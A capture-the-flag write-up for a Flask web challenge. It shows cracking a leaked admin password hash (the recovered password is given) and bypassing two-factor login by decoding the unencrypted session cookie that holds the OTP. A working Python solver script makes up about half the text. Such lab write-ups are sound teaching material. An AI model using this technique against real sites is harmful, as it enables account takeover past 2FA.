# Credential Stuffing

- **Link:** https://learn.cylabacademy.org/library/765
- **Category:** Web Exploitation
- **Difficulty:** Medium

<!-- Only retired or always-open challenges here, never one from a competition
     that's still running. Write the flag as picoCTF{redacted}. -->

## The challenge

Seems like some data has been leaked! Can you get the flag?

You can get started [here](http://xebec.cylabacademy.net:15783/) to find the flag!

The application code can be found [here](https://challenge-files.cylabacademy.net/library/cc330db52da2dc6acc6c048dc1e5af8cd0a60f0d58e354d644f5d9ee77bb5440/app.py).

The leaked data can be found [here](https://challenge-files.cylabacademy.net/library/cc330db52da2dc6acc6c048dc1e5af8cd0a60f0d58e354d644f5d9ee77bb5440/users.db).




## How I solved it

Inspecting the files given, the app.py is quite simple, and it was immediately obvious that the issue is that the secret_otp is a session value that stores the otp and that the otp from the form is compared against it.

Looking at users.db, the admin hash is leaked, and 2fa is turned on, so we may attack it with a CrackStation, which pops out the password "apple@123".

Logging in as the admin, we see an OTP verification page. As previously established, the required value is in the session cookie, and copying it from the browser cookies, we can see that it is only signed by flask and not encrypted, which is the default setting, and we are able to decrypt the data using a flask cookie decoder to see the secret OTP and use it to log in, and get the flag. 

A proof of concept is shown below.


## What tripped me up

Initially, I misunderstood what the session storage meant, but quickly remembered that flask stores session values in a cookie.

## What I learned

Most concepts in this challenge are familiar, so I am using this opportunity to write a script to automatically solve the challenge.
The script is below:

```
import requests
import sys
import traceback
import base64
import zlib
import json
import re

def solve():
	if len(sys.argv) < 2:
		print("Usage : python solver.py <url of chall>:<port>")
		sys.exit(1)

	login_site = sys.argv[1] + "/login"
	otp_site = sys.argv[1] + "/two_fa"

	with requests.Session() as session:
		try:
			payload = {"username" : "admin", "password" : "apple@123"} # From decoded users.db
			response = session.post(login_site, data=payload)
			session_cookie = session.cookies.get_dict()["session"]
			cookie = json.loads(decode_flask_cookie(session_cookie))
			otp = cookie["otp_secret"]
			solution = {"otp" : otp}
			solved = session.post(otp_site, data=solution)
			flag = re.search(r'academy\{[^}]+\}', solved.text).group()
			print(flag)
		
		except Exception as msg:
			print("Please check your url : " + login_site)
			print("error text : ")
			print(msg)
			sys.exit(1)


def decode_flask_cookie(cookie : str) -> str:
	compressed = False
	if cookie.startswith('.'):
		compressed = True
		cookie = cookie[1:]
	
	payload = cookie.split('.')[0]

	payload += '=' * (-len(payload) % 4)
	decoded_bytes = base64.urlsafe_b64decode(payload)
	if compressed:
		decoded_bytes = zlib.decompress(decoded_bytes)
	return decoded_bytes.decode('utf-8')


if __name__ == "__main__":
	solve()
	print("Solved!")

```
